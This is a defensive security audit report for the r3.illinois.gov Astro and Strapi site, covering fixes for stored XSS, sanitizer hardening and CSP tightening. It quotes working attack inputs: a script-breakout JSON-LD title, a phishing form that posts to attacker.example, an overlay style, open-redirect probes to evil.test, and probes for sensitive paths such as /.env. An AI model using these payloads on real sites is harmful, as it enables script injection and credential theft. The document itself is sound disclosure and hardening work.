# R3 Red/Blue Security Audit — r3.illinois.gov

**Date:** 2026-12-11 · **Target:** production (`https://r3.illinois.gov`) and the `main` branch at v1.0.17
**Stack under test:** Astro 7.5.0 static build on Netlify, Vue islands, Strapi (`r3.icjia-api.cloud`) as build-time CMS
**Method:** red = attack the site the way an outsider or a compromised CMS account would; blue = check each defensive control, fix what the red pass found, and leave a regression test behind
**Tools:** curl, Playwright 1.60 (Chromium), jsdom, `pnpm audit`, pattern scans of the repo, its git history and the built `dist/`

This is the first security pass since the March 2026 red-team review, and the
first on the Astro 7 stack (v1.0.16).

---

## Executive summary

| | Count |
|---|---|
| Findings in this repo | **5** — 1 medium, 4 low. **All fixed in v1.0.19.** |
| Open items in this repo | 4 — all low or informational, listed with recommendations. One (O3) was addressed in v1.0.20 |
| Findings on the CMS / mail backends | 6 — 2 medium, 3 low, 1 informational. **Not fixable here**; reported privately, details withheld |
| Controls tested and holding | 14 |

**The one that mattered:** a news title or summary containing `</script>`
broke out of the page's JSON-LD block and ran as script. It needed CMS author
access, which is exactly the threat the markdown sanitizer exists to stop, and
it bypassed that sanitizer completely. Confirmed executing in Chromium on a
probe page; fixed and pinned by tests.

**The sanitizer held against script execution.** 74 hostile payloads — script injection,
dangerous URL schemes, `markdown-it-attrs` attribute injection, 16 ArcGIS
iframe allow-list bypass attempts, mutation XSS, DOM clobbering — were
rendered through `renderMarkdown()` and loaded in a real browser. Nothing
executed and no request left for an attacker host.

**Nothing in this audit wrote data anywhere.** No contact-form submission, no
GraphQL mutation, no login attempt, no load testing. Backend checks were
single read-only requests returning IDs or headers only.

---

## Scope and threat model

| Actor | What they can do | Covered by |
|---|---|---|
| Anonymous visitor | Request any URL, craft query strings, read everything the site ships | Sections 2, 3, 5 |
| Compromised or malicious CMS author | Save arbitrary markdown/HTML and titles into Strapi; the next build publishes it | Sections 1, 4 |
| Network or third-party attacker | Tamper with dependencies or third-party scripts | Section 6 |
| Anonymous caller of the backends | Call the Strapi and mail APIs directly | Section 7 |

**Out of scope / not tested:** denial of service, credential attacks on the
Strapi admin, any state-changing request, the Netlify account and its access
controls, DNS, and TLS cipher configuration. Where the lack of a write test
leaves a question open, the finding says so.

---

## Findings fixed in v1.0.19

### F1 — Stored XSS through JSON-LD (medium) — FIXED

**Where:** `src/layouts/BaseLayout.astro`, `src/pages/news/[slug].astro`

Both wrote structured data with
`<script type="application/ld+json" set:html={JSON.stringify(schema)} />`.
`set:html` is unescaped, and `JSON.stringify` does not escape `<`. The HTML
parser ends a script element at the first `</script>` regardless of JSON
quoting, so a Strapi news title of

```
Annual report</script><script>alert(document.domain)</script>
```

closes the JSON-LD block and opens a second, executable script. The news
schema takes `title` and `summary` straight from Strapi.

**Proof:** a temporary page using the same pattern was built and opened in
Chromium; the injected script ran (`window.__jsonldXss === 1`). The CSP did
not stop it because `script-src` allows `'unsafe-inline'`. The probe page was
deleted before any commit.

**Fix:** `jsonLdString()` in `src/lib/schemas.ts` escapes `<`, `>`, `&`,
U+2028 and U+2029 as `\uXXXX`. The JSON is identical once parsed — all 34
JSON-LD blocks in the build round-trip to the same data.

**Note for sibling sites:** `docs/astro-conversion-checklist-v6.4.md` called
this pattern "fine — non-executable". That line is corrected in the same
release. Any site built from the checklist should be checked.

### F2 — Form controls allowed in CMS content (low) — FIXED

**Where:** `src/lib/markdown.ts`

DOMPurify keeps `<form>`, `<input>` and `<button>` by default. A CMS body of
`<form action="https://attacker.example/"><input type="password">…` rendered
as a working form on a `.gov` page — credential phishing with no script, and
no CSP directive restricted where it could post.

**Fix:** form controls are now forbidden in markdown output (`FORBID_TAGS`),
along with the `formaction` and `srcdoc` attributes. No current content uses
them; the site's own forms are components, not markdown. `form-action 'self'`
was added to the CSP as a second layer (F5).

### F3 — Inline styles could overlay the page (low) — FIXED

**Where:** `src/lib/markdown.ts`

`style` is allowed because authored content uses it (`margin-left`,
`overflow-x`, a font size). That also allowed
`<a href="…" style="position:fixed;inset:0;z-index:9999">`, an invisible link
over the whole viewport, so that any click navigates to the attacker's URL.

**Fix:** a sanitizer hook reduces every `style` attribute to an allow-list of
layout-neutral properties (margins, padding, sizes, text and font properties,
colours, borders, overflow, float, display). `position`, `inset`/`top`…,
`z-index`, `transform` and anything carrying a `url()` are dropped.

The hook works on the **parsed** declaration (jsdom's CSSOM), not on the
attribute text. A first version matched `position:` with a regular expression;
an automated review of the commit pointed out that
`position/**/:fixed` and `\70osition:fixed` are both `position: fixed` to a
browser and would pass it. Both are now in the corpus, along with a
`transform`-based overlay and a styled MathML element.

The inline styles in today's content survive; they are re-serialised
(`margin-left: 40px` gains a trailing `;`, hex colours become `rgb()`), with
no visual change.

### F4 — External-link warning could be skipped (low) — FIXED

**Where:** `src/layouts/BaseLayout.astro`

The "You are leaving R3" dialog skipped trusted hosts with an unanchored test,
`/illinois\.gov|arcgis\.com|…/.test(host)`, which also passed
`illinois.gov.attacker.example`. Impact is limited to a missing warning.

**Fix:** the test is anchored to the end of the hostname:
`/(^|\.)(illinois\.gov|arcgis\.com|icjia-api\.cloud)$/i`.

### F5 — CSP left four directives open (low) — FIXED

**Where:** `netlify.toml`

`base-uri`, `form-action` and `frame-ancestors` do not inherit from
`default-src`, so they were unrestricted; `object-src` inherited `'self'`.

**Fix:** added `object-src 'none'; base-uri 'self'; form-action 'self';
frame-ancestors 'self'`. The contact form submits with `fetch` (governed by
`connect-src`) and the 404 search form posts to `/search/`, so neither is
affected.

---

## Open items in this repo

None of these is exploitable on its own. Listed so the decision to leave them
is a recorded one.

| # | Item | Severity | Recommendation |
|---|---|---|---|
| O1 | `script-src` allows `'unsafe-inline'` | Low | This is why F1 was exploitable despite a CSP. The site has a handful of inline scripts (JSON-LD, the layout script, Plausible). Moving to hashes or nonces would make the CSP a real second layer against any future injection. Worth a dedicated change with a Deploy Preview check. |
| O2 | Build fetches any `http(s)://….pdf` URL found in a CMS body | Low | `src/lib/pdfText.ts` downloads and parses every PDF link at build time, from any host, including plain `http`. A CMS author can make the Netlify build fetch an arbitrary URL. All 15 PDFs indexed today are on `*.icjia-api.cloud`; restricting to `https` and an allow-list of hosts would close it at the cost of not indexing PDFs hosted elsewhere. |
| O3 | Contact form has no client-side abuse controls | Low | **Addressed in v1.0.20.** As found: no honeypot, no length caps, and "success" shown even when both requests failed. Now: a honeypot field, a minimum time before a submission is accepted, a 60-second cooldown per browser session, length caps and format checks on every field, and an error (with the R3 email address) when neither endpoint accepts the message. Rules in `astro/src/lib/contactForm.ts`. These filter form-filling bots and malformed input; they cannot stop a direct POST to the endpoints, so rate limiting and the same limits are still needed server-side. |
| O4 | Header hygiene | Info | `X-XSS-Protection: 1; mode=block` is obsolete and can be removed or set to `0`. `img-src` allows any `https:` host (deliberate: authors paste external image URLs). HSTS is `max-age=31536000` without `includeSubDomains`. There is no `/.well-known/security.txt`. |

---

## Backend findings — reported privately

Six findings were made on the systems behind the site — the Strapi CMS
(`r3.icjia-api.cloud`) and the mail relay (`mail.icjia.cloud`): 2 medium,
3 low, 1 informational. They concern configuration of those services, cannot
be fixed from this repository, and were unresolved when this was written, so
their details are **not published here**. They have been written up
separately for the API owner.

All were found with single unauthenticated, read-only requests. No mutation
was executed and no form was submitted, which leaves two questions the API
owner should answer directly: what the anonymous role is permitted to write,
and whether the mail relay rate-limits and validates server-side.

The checks that matter most to this site's visitors passed: contact-form
submissions and user records are not readable anonymously.

---

## Controls tested and holding

### 1. Markdown sanitizer (`src/lib/markdown.ts`)

74 payloads in `tests/unit/fixtures/xss-payloads.ts`, each rendered through
`renderMarkdown()` and then loaded in Chromium with dialogs, console and
network watched, and every link, button and paragraph hovered.

| Category | Payloads | Result |
|---|---|---|
| Script execution (`<script>`, `onerror`, SVG, `ontoggle`, null bytes, comment and CDATA tricks) | 16 | None executed |
| Dangerous URL schemes (`javascript:`, entity-encoded, tab- and U+2028-split, `data:text/html`, `vbscript:`) | 11 | All stripped or left as inert text |
| `markdown-it-attrs` attribute injection (`{onclick=…}`, `{href=javascript:…}`, `{srcdoc=…}`) | 5 | All stripped |
| iframe allow-list bypass (look-alike hosts, userinfo, backslashes, `http`, protocol-relative, whitespace, newline, `data:`, `srcdoc` and `onload` beside an allowed `src`) | 16 | Only genuine `https://*.arcgis.com/` frames survive |
| Disallowed elements (`object`, `embed`, `meta`, `base`, `link`, `style`) | 7 | All removed |
| Phishing / UI redress (credential forms, overlays via `position`, CSS comments, CSS escapes, `transform`, MathML/SVG; `url()` beacons) | 10 | Removed after F2 and F3 |
| Mutation XSS (noscript, math/mglyph, svg/style, nested form, template) | 6 | None executed |
| DOM clobbering (`name`, `id`) | 3 | Handles stripped |

Browser result: 0 dialogs, 0 `<script>` elements, 0 inline handlers, 0
script-scheme URLs, 0 form controls, 0 elements with a computed `position`
other than `static`/`relative`, 0 requests to the attacker host.

### 2. Client-side script

- **Search (`Search.vue`)** — the only `v-html` on the site renders result
  snippets. Text is HTML-escaped before the `<mark>` is added; the `?q=`
  deep-link goes into a text input, never into markup.
- **Dialog (`Dialog.vue`)** — title and body are text interpolation; the
  confirm link is `rel="noopener noreferrer"`.
- No `eval`, `new Function`, `document.write`, `innerHTML`, `postMessage`
  handler, cookie or web-storage use anywhere in `src/`.
- No source maps are published.

### 3. Response headers (production)

| Header | Value | |
|---|---|---|
| `Strict-Transport-Security` | `max-age=31536000` | OK |
| `Content-Security-Policy` | `default-src 'self'`, no `unsafe-eval`, no wildcards in `script-src` | OK — see F5, O1 |
| `X-Frame-Options` | `SAMEORIGIN` | OK |
| `X-Content-Type-Options` | `nosniff` | OK |
| `Referrer-Policy` | `strict-origin-when-cross-origin` | OK |
| `Permissions-Policy` | camera, microphone, geolocation all denied | OK |
| CORS | No `Access-Control-Allow-Origin` on any response | OK |

`http://` redirects to `https://` with a 301.

### 4. Other injection paths for CMS data

Every `href`/`src` bound to CMS data was traced. Internal paths are built from
slugs, attachment URLs go through `absoluteMediaURL()`, and Astro escapes text
interpolation. A unit test now fails if any `set:html` consumes something
other than `renderMarkdown()` output or `jsonLdString()`.

### 5. Exposure and routing

- 23 sensitive paths probed (`/.git/config`, `/.env`, `/package.json`,
  `/netlify.toml`, `/node_modules/`, `/admin`, `/preview/`, `/sandbox/`, …):
  all 404.
- `PUT`, `DELETE` and `TRACE` return 405.
- Open-redirect attempts (`//evil.test/`, `/%2f%2fevil.test`, `/\evil.test/`,
  `/funding?next=…`) do not leave the origin.
- `searchIndex.json` contains only published content already on the site.

### 6. Supply chain and secrets

- `pnpm audit`: no known vulnerabilities. Dependabot: 0 open alerts.
- Install scripts are limited to `esbuild` and `sharp`
  (`pnpm.onlyBuiltDependencies`).
- No secrets in tracked files, in git history (pattern scan for AWS, GitHub,
  JWT and private-key formats) or in `dist/`. The app uses no secret
  environment variables; every `PUBLIC_*` value is a public URL.
- One third-party script, Plausible, self-hosted on `plausible.icjia.cloud`.
  It has no SRI hash, which is normal for a script the vendor updates in
  place.

---

## Regression tests added

| Test | What it pins |
|---|---|
| `tests/unit/markdown-redteam.test.ts` (+ `fixtures/xss-payloads.ts`) | All 74 payloads, asserted on the parsed DOM; plus that legitimate iframes, inline styles, links, images and tables still render |
| `tests/unit/jsonld.test.ts` | `jsonLdString()` escaping and round-trip; no template uses a bare `JSON.stringify` in `set:html`; every `set:html` consumes sanitized markdown or escaped JSON-LD |
| `tests/e2e/security.spec.ts` | Built pages carry no inline handlers or script-scheme URLs; JSON-LD parses and contains no `<`/`>`; no form controls inside CMS bodies; the external-link warning fires for look-alike hosts; the CSP in `netlify.toml` names the hardened directives |

To re-run: `pnpm test` and `pnpm test:e2e` from `astro/`. To extend the red
pass, add a payload to `tests/unit/fixtures/xss-payloads.ts`.

**Result at v1.0.19:** 225/225 unit tests, 275 e2e passed with 1 skipped,
`astro check` 0/0/0.
